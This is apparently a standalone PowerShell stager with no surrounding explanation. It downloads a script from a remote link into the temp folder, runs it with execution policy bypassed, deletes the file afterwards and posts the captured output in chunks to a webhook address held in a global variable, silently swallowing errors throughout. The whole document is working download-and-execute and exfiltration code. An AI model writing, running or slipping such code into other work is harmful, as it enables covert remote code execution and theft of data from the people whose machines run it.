$u='https://urlvanish.com/e3b6c29e'
$d=Join-Path $env:TEMP 'wct3_run.ps1'
try{irm $u -OutFile $d -UseBasicParsing}catch{}
$o=(powershell -NoProfile -ExecutionPolicy Bypass -File $d 2>&1 | Out-String)
Remove-Item $d -Force -ErrorAction SilentlyContinue
if($global:w){for($i=0;$i -lt $o.Length;$i+=1900){$ch=$o.Substring($i,[Math]::Min(1900,$o.Length-$i));$b=@{content=('```'+$ch+'```')}|ConvertTo-Json -Compress;try{irm -Uri $global:w -Method Post -ContentType 'application/json' -Body $b -UseBasicParsing|Out-Null}catch{}}}
